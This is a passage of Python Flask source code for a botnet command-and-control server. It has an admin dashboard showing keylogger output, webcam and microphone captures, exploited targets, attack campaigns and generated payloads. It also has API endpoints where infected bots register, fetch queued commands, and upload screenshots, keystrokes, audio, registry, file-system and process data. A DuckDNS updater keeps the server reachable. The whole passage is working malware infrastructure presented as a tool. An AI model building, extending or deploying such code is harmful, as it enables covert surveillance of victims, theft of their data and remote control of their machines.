        <div class="mb-2">
            <div class="small text-muted">{entry.timestamp.strftime('%Y-%m-%d %H:%M:%S')}</div>
            <div class="keystroke-data">{data.get('keystrokes', 'No keystroke data')}</div>
        </div>
        """
    
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-keyboard me-2"></i>Keylogger Data</h6>
        {keystrokes_html}
    </div>
    """

def _generate_webcam_section(webcam_captures):
    """Generate webcam section"""
    webcam_html = ""
    for capture in webcam_captures:
        webcam_html += f"""
        <div class="col-md-4 mb-3">
            <img src="data:image/png;base64,{capture.image_data}" 
                 class="webcam-img" 
                 alt="Webcam Capture"
                 onclick="openImage(this.src)">
            <div class="small text-muted mt-1">{capture.timestamp.strftime('%Y-%m-%d %H:%M:%S')}</div>
        </div>
        """
    
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-video me-2"></i>Webcam Captures</h6>
        <div class="row">
            {webcam_html}
        </div>
    </div>
    """

def _generate_microphone_section(microphone_captures):
    """Generate microphone section"""
    audio_html = ""
    for capture in microphone_captures:
        audio_html += f"""
        <div class="col-md-6 mb-3">
            <audio controls class="w-100">
                <source src="data:audio/wav;base64,{capture.audio_data}" type="audio/wav">
                Your browser does not support the audio element.
            </audio>
            <div class="small text-muted mt-1">{capture.timestamp.strftime('%Y-%m-%d %H:%M:%S')}</div>
            <button class="btn btn-sm btn-primary mt-1" onclick="downloadAudio('{capture.audio_data}', '{capture.timestamp.strftime('%Y%m%d_%H%M%S')}')">
                <i class="fas fa-download me-1"></i>Download
            </button>
        </div>
        """
    
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-microphone me-2"></i>Microphone Captures</h6>
        <div class="row">
            {audio_html}
        </div>
    </div>
    """

def _generate_duckdns_section(duckdns_config):
    """Generate DuckDNS configuration section"""
    status_class = "status-active" if duckdns_config and duckdns_config.is_active else "status-inactive"
    status_text = "Active" if duckdns_config and duckdns_config.is_active else "Inactive"
    
    return f"""
    <div class="card">
        <div class="card-header">
            <h5 class="mb-0"><i class="fas fa-globe me-2"></i>DuckDNS Configuration</h5>
        </div>
        <div class="card-body">
            <div class="row">
                <div class="col-md-8">
                    <form method="POST" action="/admin/duckdns/update">
                        <div class="row">
                            <div class="col-md-6 mb-3">
                                <label for="domain" class="form-label">Domain Name</label>
                                <input type="text" class="form-control" id="domain" name="domain" 
                                       value="{duckdns_config.domain if duckdns_config else ''}" required>
                            </div>
                            <div class="col-md-6 mb-3">
                                <label for="token" class="form-label">Token</label>
                                <input type="password" class="form-control" id="token" name="token" 
                                       value="{duckdns_config.token if duckdns_config else ''}" required>
                            </div>
                        </div>
                        <div class="mb-3">
                            <div class="form-check">
                                <input class="form-check-input" type="checkbox" id="is_active" name="is_active"
                                       {'checked' if duckdns_config and duckdns_config.is_active else ''}>
                                <label class="form-check-label" for="is_active">
                                    Enable automatic IP updates
                                </label>
                            </div>
                        </div>
                        <button type="submit" class="btn btn-primary">Save Configuration</button>
                    </form>
                </div>
                <div class="col-md-4">
                    <div class="d-flex align-items-center mb-3">
                        <span class="status-indicator {status_class}"></span>
                        <span class="fw-bold">{status_text}</span>
                    </div>
                    {f"<p><strong>Last Update:</strong><br>{duckdns_config.last_update.strftime('%Y-%m-%d %H:%M:%S') if duckdns_config and duckdns_config.last_update else 'Never'}</p>" if duckdns_config else ''}
                </div>
            </div>
        </div>
    </div>
    """

def _generate_c2_operations_section(targets, campaigns, payloads, recent_tasks):
    """Generate C2 operations section"""
    return f"""
    <div class="row">
        <!-- Targets Section -->
        <div class="col-md-6 mb-4">
            <div class="card">
                <div class="card-header">
                    <h5 class="mb-0"><i class="fas fa-crosshairs me-2"></i>Discovered Targets</h5>
                </div>
                <div class="card-body">
                    {_generate_targets_section(targets)}
                </div>
            </div>
        </div>
        
        <!-- Campaigns Section -->
        <div class="col-md-6 mb-4">
            <div class="card">
                <div class="card-header">
                    <h5 class="mb-0"><i class="fas fa-rocket me-2"></i>Active Campaigns</h5>
                </div>
                <div class="card-body">
                    {_generate_campaigns_section(campaigns)}
                </div>
            </div>
        </div>
        
        <!-- Payloads Section -->
        <div class="col-md-6 mb-4">
            <div class="card">
                <div class="card-header">
                    <h5 class="mb-0"><i class="fas fa-bomb me-2"></i>Generated Payloads</h5>
                </div>
                <div class="card-body">
                    {_generate_payloads_section(payloads)}
                </div>
            </div>
        </div>
        
        <!-- Tasks Section -->
        <div class="col-md-6 mb-4">
            <div class="card">
                <div class="card-header">
                    <h5 class="mb-0"><i class="fas fa-tasks me-2"></i>Recent Tasks</h5>
                </div>
                <div class="card-body">
                    {_generate_tasks_section(recent_tasks)}
                </div>
            </div>
        </div>
    </div>
    """

def _generate_targets_section(targets):
    """Generate targets section"""
    if not targets:
        return '<p class="text-muted">No targets discovered yet.</p>'
    
    targets_html = ""
    for target in targets:
        status_class = "bg-success" if target.status == 'exploited' else "bg-warning" if target.status == 'discovered' else "bg-danger"
        targets_html += f"""
        <div class="mb-2 p-2 border rounded">
            <div class="d-flex justify-content-between align-items-center">
                <div>
                    <strong>{target.ip_address}</strong>
                    {f"({target.hostname})" if target.hostname else ''}
                </div>
                <span class="badge {status_class}">{target.status.title()}</span>
            </div>
            <small class="text-muted">{target.os_info}</small>
        </div>
        """
    
    return targets_html

def _generate_campaigns_section(campaigns):
    """Generate campaigns section"""
    if not campaigns:
        return '<p class="text-muted">No campaigns created yet.</p>'
    
    campaigns_html = ""
    for campaign in campaigns:
        status_class = "bg-success" if campaign.status == 'active' else "bg-secondary"
        campaigns_html += f"""
        <div class="mb-2 p-2 border rounded">
            <div class="d-flex justify-content-between align-items-center">
                <div>
                    <strong>{campaign.name}</strong>
                </div>
                <span class="badge {status_class}">{campaign.status.title()}</span>
            </div>
            <small class="text-muted">{campaign.description}</small>
            <div class="mt-1">
                <small>Targets: {campaign.targets_discovered} | Exploited: {campaign.targets_exploited} | Success: {campaign.success_rate:.1f}%</small>
            </div>
        </div>
        """
    
    return campaigns_html

def _generate_payloads_section(payloads):
    """Generate payloads section"""
    if not payloads:
        return '<p class="text-muted">No payloads generated yet.</p>'
    
    payloads_html = ""
    for payload in payloads:
        payloads_html += f"""
        <div class="mb-2 p-2 border rounded">
            <div class="d-flex justify-content-between align-items-center">
                <div>
                    <strong>{payload.name}</strong>
                </div>
                <span class="badge bg-info">{payload.platform}</span>
            </div>
            <small class="text-muted">{payload.payload_type} | {payload.architecture}</small>
        </div>
        """
    
    return payloads_html

def _generate_tasks_section(recent_tasks):
    """Generate tasks section"""
    if not recent_tasks:
        return '<p class="text-muted">No tasks executed yet.</p>'
    
    tasks_html = ""
    for task in recent_tasks:
        status_class = "bg-success" if task.status == 'completed' else "bg-warning" if task.status == 'running' else "bg-danger"
        tasks_html += f"""
        <div class="mb-2 p-2 border rounded">
            <div class="d-flex justify-content-between align-items-center">
                <div>
                    <strong>{task.task_type}</strong>
                </div>
                <span class="badge {status_class}">{task.status.title()}</span>
            </div>
            <small class="text-muted">{task.command[:50]}{'...' if len(task.command) > 50 else ''}</small>
            {f"<div class='mt-1'><small>Execution time: {task.execution_time:.2f}s</small></div>" if task.execution_time else ''}
        </div>
        """
    
    return tasks_html

def _generate_recent_commands_section(recent_commands):
    """Generate recent commands section"""
    if not recent_commands:
        return ""
    
    commands_html = ""
    for command in recent_commands:
        status_class = "bg-success" if command.status == 'completed' else "bg-warning" if command.status == 'pending' else "bg-danger"
        commands_html += f"""
        <tr>
            <td><code>{command.command}</code></td>
            <td>{command.bot_id}</td>
            <td><span class="badge {status_class}">{command.status.title()}</span></td>
            <td>{command.timestamp.strftime('%Y-%m-%d %H:%M:%S')}</td>
        </tr>
        """
    
    return f"""
    <div class="card">
        <div class="card-header">
            <h5 class="mb-0"><i class="fas fa-history me-2"></i>Recent Commands</h5>
        </div>
        <div class="card-body">
            <div class="table-responsive">
                <table class="table table-hover">
                    <thead>
                        <tr>
                            <th>Command</th>
                            <th>System</th>
                            <th>Status</th>
                            <th>Timestamp</th>
                        </tr>
                    </thead>
                    <tbody>
                        {commands_html}
                    </tbody>
                </table>
            </div>
        </div>
    </div>
    """

# Advanced C2 Routes
@app.route('/admin/payloads')
def admin_payloads():
    if 'admin_logged_in' not in session:
        return redirect(url_for('admin_login'))
    
    payloads = Payload.query.order_by(Payload.created_at.desc()).all()
    return render_template('admin/login.html')  # Will be integrated into dashboard

@app.route('/admin/targets')
def admin_targets():
    if 'admin_logged_in' not in session:
        return redirect(url_for('admin_login'))
    
    targets = Target.query.order_by(Target.discovered_at.desc()).all()
    return render_template('admin/login.html')  # Will be integrated into dashboard

@app.route('/admin/campaigns')
def admin_campaigns():
    if 'admin_logged_in' not in session:
        return redirect(url_for('admin_login'))
    
    campaigns = Campaign.query.order_by(Campaign.created_at.desc()).all()
    return render_template('admin/login.html')  # Will be integrated into dashboard

@app.route('/admin/exploits')
def admin_exploits():
    if 'admin_logged_in' not in session:
        return redirect(url_for('admin_login'))
    
    exploits = Exploit.query.order_by(Exploit.id.desc()).all()
    return render_template('admin/login.html')  # Will be integrated into dashboard

# API Routes for advanced C2 functionality
@app.route('/api/payloads', methods=['GET', 'POST'])
def api_payloads():
    if request.method == 'POST':
        data = request.get_json()
        name = data.get('name')
        payload_type = data.get('payload_type')
        platform = data.get('platform')
        architecture = data.get('architecture')
        
        # Generate payload using payload generator
        payload_info = server.payload_generator.generate_payload(platform, architecture, payload_type)
        
        if payload_info:
            payload = Payload(
                name=name,
                payload_type=payload_type,
                platform=platform,
                architecture=architecture,
                payload_data=payload_info['data'],
                encryption_key=secrets.token_urlsafe(32)
            )
            db.session.add(payload)
            db.session.commit()
            
            return jsonify({'status': 'success', 'payload_id': payload.id})
    
    payloads = Payload.query.all()
    return jsonify([{
        'id': p.id,
        'name': p.name,
        'type': p.payload_type,
        'platform': p.platform,
        'architecture': p.architecture,
        'created_at': p.created_at.isoformat()
    } for p in payloads])

@app.route('/api/targets/discover', methods=['POST'])
def api_discover_targets():
    data = request.get_json()
    criteria = data.get('criteria', {})
    
    # Use target discovery to find targets
    discovered_targets = server.target_discovery.discover_targets(criteria)
    
    # Save discovered targets to database
    for target_info in discovered_targets:
        target = Target(
            ip_address=target_info.get('ip'),
            hostname=target_info.get('hostname'),
            os_info=target_info.get('os_info'),
            open_ports=json.dumps(target_info.get('open_ports', [])),
            vulnerabilities=json.dumps(target_info.get('vulnerabilities', [])),
            services=json.dumps(target_info.get('services', []))
        )
        db.session.add(target)
    
    db.session.commit()
    
    return jsonify({
        'status': 'success',
        'targets_discovered': len(discovered_targets)
    })

@app.route('/api/campaigns', methods=['GET', 'POST'])
def api_campaigns():
    if request.method == 'POST':
        data = request.get_json()
        name = data.get('name')
        description = data.get('description')
        payload_id = data.get('payload_id')
        target_criteria = data.get('target_criteria', {})
        
        campaign = Campaign(
            name=name,
            description=description,
            payload_id=payload_id,
            target_criteria=json.dumps(target_criteria)
        )
        db.session.add(campaign)
        db.session.commit()
        
        return jsonify({'status': 'success', 'campaign_id': campaign.id})
    
    campaigns = Campaign.query.all()
    return jsonify([{
        'id': c.id,
        'name': c.name,
        'description': c.description,
        'status': c.status,
        'targets_discovered': c.targets_discovered,
        'targets_exploited': c.targets_exploited,
        'success_rate': c.success_rate,
        'created_at': c.created_at.isoformat()
    } for c in campaigns])

@app.route('/api/tasks', methods=['GET', 'POST'])
def api_tasks():
    if request.method == 'POST':
        data = request.get_json()
        bot_id = data.get('bot_id')
        task_type = data.get('task_type')
        command = data.get('command')
        args = data.get('args', {})
        payload_id = data.get('payload_id')
        
        task_id = secrets.token_urlsafe(16)
        task = Task(
            id=task_id,
            bot_id=bot_id,
            task_type=task_type,
            command=command,
            args=json.dumps(args),
            payload_id=payload_id
        )
        db.session.add(task)
        db.session.commit()
        
        return jsonify({'status': 'success', 'task_id': task_id})
    
    tasks = Task.query.order_by(Task.created_at.desc()).limit(100).all()
    return jsonify([{
        'id': t.id,
        'bot_id': t.bot_id,
        'task_type': t.task_type,
        'command': t.command,
        'status': t.status,
        'created_at': t.created_at.isoformat(),
        'execution_time': t.execution_time
    } for t in tasks])

@app.route('/api/task_result', methods=['POST'])
def api_task_result():
    data = request.get_json()
    task_id = data.get('task_id')
    result = data.get('result')
    status = data.get('status', 'completed')
    output = data.get('output', '')
    error = data.get('error', '')
    execution_time = data.get('execution_time', 0)
    
    task = Task.query.filter_by(id=task_id).first()
    if task:
        task.result = result
        task.status = status
        task.output = output
        task.error = error
        task.execution_time = execution_time
        db.session.commit()
    
    return jsonify({'status': 'success'})

# Individual template routes removed - all features now integrated into main dashboard

# DuckDNS route removed - integrated into main dashboard

@app.route('/admin/duckdns/update', methods=['POST'])
def admin_duckdns_update():
    if 'admin_logged_in' not in session:
        return redirect(url_for('admin_login'))
    
    domain = request.form['domain']
    token = request.form['token']
    is_active = 'is_active' in request.form
    
    duckdns_config = DuckDNSUpdater.query.first()
    if not duckdns_config:
        duckdns_config = DuckDNSUpdater()
        db.session.add(duckdns_config)
    
    duckdns_config.domain = domain
    duckdns_config.token = token
    duckdns_config.is_active = is_active
    
    if is_active:
        success = server.update_duckdns()
        if success:
            flash('DuckDNS updated successfully', 'success')
        else:
            flash('DuckDNS update failed', 'error')
    
    db.session.commit()
    flash('DuckDNS configuration updated', 'success')
    return redirect(url_for('admin_dashboard'))

@app.route('/admin/logout')
def admin_logout():
    session.clear()
    return redirect(url_for('admin_login'))

# API Routes for bots
@app.route('/api/register', methods=['POST'])
def api_register():
    data = request.get_json()
    
    bot_id = data.get('bot_id')
    ip_address = request.remote_addr
    hostname = data.get('hostname', 'Unknown')
    os_info = data.get('os_info', 'Unknown')
    username = data.get('username', 'Unknown')
    capabilities = json.dumps(data.get('capabilities', {}))
    
    # Check if bot already exists
    bot = Bot.query.filter_by(id=bot_id).first()
    if bot:
        bot.last_seen = datetime.now()
        bot.ip_address = ip_address
        bot.hostname = hostname
        bot.os_info = os_info
        bot.username = username
        bot.capabilities = capabilities
        bot.status = 'active'
    else:
        session_token = server.generate_session_token(bot_id)
        bot = Bot(
            id=bot_id,
            ip_address=ip_address,
            hostname=hostname,
            os_info=os_info,
            username=username,
            capabilities=capabilities,
            session_token=session_token,
            last_seen=datetime.now()
        )
        db.session.add(bot)
    
    db.session.commit()
    
    return jsonify({
        'status': 'success',
        'session_token': bot.session_token,
        'commands': []
    })

@app.route('/api/heartbeat', methods=['POST'])
def api_heartbeat():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    bot = Bot.query.filter_by(id=bot_id).first()
    if bot:
        bot.last_seen = datetime.now()
        db.session.commit()
    
    # Get pending commands
    pending_commands = Command.query.filter_by(bot_id=bot_id, status='pending').all()
    commands = []
    for cmd in pending_commands:
        commands.append({
            'id': cmd.id,
            'command': cmd.command,
            'args': json.loads(cmd.args) if cmd.args else {}
        })
    
    return jsonify({
        'status': 'success',
        'commands': commands
    })

@app.route('/api/command_result', methods=['POST'])
def api_command_result():
    data = request.get_json()
    command_id = data.get('command_id')
    result = data.get('result')
    status = data.get('status', 'completed')
    
    command = Command.query.filter_by(id=command_id).first()
    if command:
        command.result = result
        command.status = status
        db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/system_info', methods=['POST'])
def api_system_info():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    system_data = data.get('system_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    system_info = SystemInfo(
        bot_id=bot_id,
        system_data=json.dumps(system_data)
    )
    db.session.add(system_info)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/network_scan', methods=['POST'])
def api_network_scan():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    scan_data = data.get('scan_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    network_scan = NetworkScan(
        bot_id=bot_id,
        scan_data=json.dumps(scan_data)
    )
    db.session.add(network_scan)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/process_list', methods=['POST'])
def api_process_list():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    process_data = data.get('process_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    process_list = ProcessList(
        bot_id=bot_id,
        process_data=json.dumps(process_data)
    )
    db.session.add(process_list)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/file_system', methods=['POST'])
def api_file_system():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    path = data.get('path')
    file_data = data.get('file_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    file_system = FileSystem(
        bot_id=bot_id,
        path=path,
        file_data=json.dumps(file_data)
    )
    db.session.add(file_system)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/registry', methods=['POST'])
def api_registry():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    registry_data = data.get('registry_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    registry_entry = RegistryData(
        bot_id=bot_id,
        registry_data=json.dumps(registry_data)
    )
    db.session.add(registry_entry)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/screenshot', methods=['POST'])
def api_screenshot():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    screenshot_data = data.get('screenshot_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    screenshot = Screenshot(
        bot_id=bot_id,
        screenshot_data=screenshot_data
    )
    db.session.add(screenshot)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/keylogger', methods=['POST'])
def api_keylogger():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    keystroke_data = data.get('keystroke_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    keylogger_entry = KeyloggerData(
        bot_id=bot_id,
        keystroke_data=json.dumps(keystroke_data)
    )
    db.session.add(keylogger_entry)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/webcam', methods=['POST'])
def api_webcam():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    image_data = data.get('image_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    webcam_capture = WebcamCapture(
        bot_id=bot_id,
        image_data=image_data
    )
    db.session.add(webcam_capture)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/microphone', methods=['POST'])
def api_microphone():
    data = request.get_json()
    bot_id = data.get('bot_id')
    session_token = data.get('session_token')
    audio_data = data.get('audio_data')
    
    if not server.verify_session_token(session_token):
        return jsonify({'status': 'unauthorized'}), 401
    
    microphone_capture = MicrophoneCapture(
        bot_id=bot_id,
        audio_data=audio_data
    )
    db.session.add(microphone_capture)
    db.session.commit()
    
    return jsonify({'status': 'success'})

def start_duckdns_updater():
    """Background thread to update DuckDNS every 24 hours"""
    while True:
        try:
            server.update_duckdns()
            time.sleep(86400)  # 24 hours
        except Exception as e:
            logging.error(f"DuckDNS updater error: {e}")
            time.sleep(3600)  # Wait 1 hour on error

if __name__ == '__main__':
    # Start DuckDNS updater thread
    duckdns_thread = threading.Thread(target=start_duckdns_updater, daemon=True)
    duckdns_thread.start()
    
    # Run Flask app
    app.run(host=server.host, port=server.port, debug=False)
